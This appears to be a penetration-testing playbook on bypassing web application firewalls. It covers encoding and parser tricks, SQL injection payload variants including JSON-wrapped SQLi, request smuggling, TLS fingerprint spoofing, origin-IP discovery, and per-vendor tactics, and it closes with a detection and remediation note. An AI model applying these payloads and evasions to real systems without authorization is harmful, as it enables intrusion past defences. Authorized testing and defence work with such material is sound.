# WAF Bypass Playbook (cross-surface) — `godmode-waf-bypass`

The exhaustive evasion playbook: every axis tied to the defense it defeats and the observable it leaves, plus per-WAF tactics. The root cause is always the same — **the WAF and the application parse/decode/route the request differently**, or the WAF never inspects the bytes at all. Fingerprint first (`wafw00f`), isolate the exact trigger, apply the smallest effective mutation, confirm at the sink. Authorized scope only; report both the bypass and the underlying vuln.

---

## 1. Decoding / normalization differential

| Defeats | Technique | Tell |
|---|---|---|
| single-decode WAF, double-decode app | double-URL `%2527`→`%27` | high decode depth |
| ASCII-only signature | unicode `\u0027`, full-width `＜`, overlong UTF-8 `%c0%bc` | non-ASCII in payload |
| contiguous-keyword regex | null/newline split `<scr%00ipt>`, `%0a` | control bytes mid-token |
| literal-string match | case toggle, inline comment `UN/**/ION` | mixed case / comments |
| one-pass keyword stripping | `UNIOUNIONN SELSELECTECT` | doubled keywords |

## 2. Logical / operator equivalents

```text
' OR 1=1   ->  ' OR 2>1 / ' OR 'a'='a' / ' OR 1 LIKE 1 / ' OR 1 BETWEEN 0 AND 2 / ' OR 1 IN (1)
AND        ->  && / %26%26
space      ->  /**/ %09 %0a %0b %0c %0d %a0 + ( ) ;  e.g. ' OR(1)=(1)
=          ->  LIKE / REGEXP / IN / <=>
```

## 3. Structured-body parser discrepancy (WAFFLED, 2025 — highest yield)

| Defeats | Technique |
|---|---|
| WAF JSON parser ≠ app JSON parser | deep nesting `{"a":{"b":"payload"}}`, comments the WAF chokes on, duplicate keys, odd whitespace/number forms |
| WAF multipart parser ≠ app | duplicate `Content-Disposition` name, boundary edge cases, missing/extra CRLF, charset tricks |
| WAF XML parser ≠ app | entity/CDATA wrapping, namespace tricks, encoding declaration mismatch |
Confirmed across AWS, Azure, Cloud Armor, Cloudflare, ModSecurity (1,207 bypasses). Fix = RFC-strict shared normalization.

## 4. JSON-wrapped SQLi (Team82, 2022)

```sql
' OR JSON_EXTRACT('{"a":1}','$.a')=1-- -       -- MySQL
' OR '{"x":"y"}'::jsonb ? 'x'-- -               -- PostgreSQL jsonb ? operator
-- also ->, ->>, @>, #>  — DB parses, signature WAF doesn't normalize (bypassed 5 major WAFs)
```

## 5. Protocol-layer (get bytes past inspection, not the parser)

| Defeats | Technique | Ref |
|---|---|---|
| body signature on a reassembled body | chunked TE with tiny chunks splitting the signature | §arsenal |
| WAF that decides before the body | HTTP/2 header/body-timing desync; downgrade mismatch | `godmode-request-smuggling` |
| body-inspection size cap | prepend tens of KB of junk; payload falls past the window | Quarkslab |
| single-value param model | HPP `?q=UNI&q=ON SELECT` (ASP.NET comma-join: ~17→70% bypass) | `godmode-parameter-pollution` (Ethiack 2025) |
| one-content-type model | flip form↔JSON↔XML↔multipart | — |

## 6. Exempted-path & routing gaps

```text
/.well-known/acme-challenge/...   -> Cloudflare 2026 bypass: challenge path skipped WAF, reached origin
/robots.txt /sitemap.xml /favicon.ico and other allowlisted static paths — probe for a routing exemption
method/path the WAF doesn't inspect (monitor-mode routes, API vs web rule scope)
```

## 7. TLS / transport fingerprint (anti-bot layer)

```text
JA3/JA4 ClientHello hash + header-order gating (AWS WAF JA4 rules 2025, Cloudflare):
  scripted clients flagged pre-payload -> present a browser-shaped TLS stack:
  curl-impersonate / utls / tls-client / hrequests, plus realistic header order & timing.
Layered IP-rate + JA4-rate + managed bot rules still catch naive spoofing — pace and rotate (authorized).
```

## 8. Go around it — origin-IP discovery (confirm scope)

```text
passive sources : crt.sh, SecurityTrails, Censys/Shodan (ssl.cert.subject.CN), old DNS, MX records,
                  favicon hash, dev/staging subdomains off the CDN, SSRF/verbose-error leaks
tools           : cloudflair, unwaf, hakoriginfinder
confirm         : curl --resolve t.example:443:<origin-ip> -H 'Host: t.example' https://t.example/
```

## 9. Per-WAF quick tactics

| WAF | Fingerprint | Probe first |
|---|---|---|
| Cloudflare | `cf-ray`, `__cf_bm`, 1020/challenge | origin IP, exempted paths (ACME), JSON/multipart, chunked, JA4 |
| AWS WAF | `x-amzn-*`, `x-amz-cf-id` | managed-rule gaps on HPP/JSON, size limits, JA3/JA4 header-order |
| Akamai | `AkamaiGHost`, `x-akamai-*`, `ak_bmsc` | header-based rules, URL normalization, Expect/desync (CVE-2025-32094) |
| Azure FD/AppGW | `x-azure-ref`, DRS block page | multipart/JSON parser diffs (WAFFLED) |
| F5 BIG-IP ASM | `TS`/`BIGipServer`, support-id page | encoding normalization, chunked TE |
| Imperva | `incap_ses`, `visid_incap`, `X-Iinfo` | parameter pollution, origin discovery |
| ModSecurity/CRS | generic 403, `Mod_Security` | paranoia-level dependent; comment/encoding mutations, versioned-keyword tampers |

---

## Detection note (for the report)
Tells: bursts of near-identical requests with incremental encoding/casing changes (payload tuning); tiny-chunk bodies; HTTP/2 with unusual framing; oversized bodies with a small suspicious tail; duplicate params/keys; direct-to-origin traffic not sourced from CDN ranges; a block-rate that drops for one client while the app still sees attack traffic. The finding is the **WAF↔app parsing/decoding/routing disagreement** (or the un-inspected path/transport) — name it precisely, because the remediation is RFC-strict shared normalization, full-body inspection regardless of size/encoding, locking the origin to the CDN (allowlist + secret header), and — above all — fixing the underlying vuln the WAF was only masking.
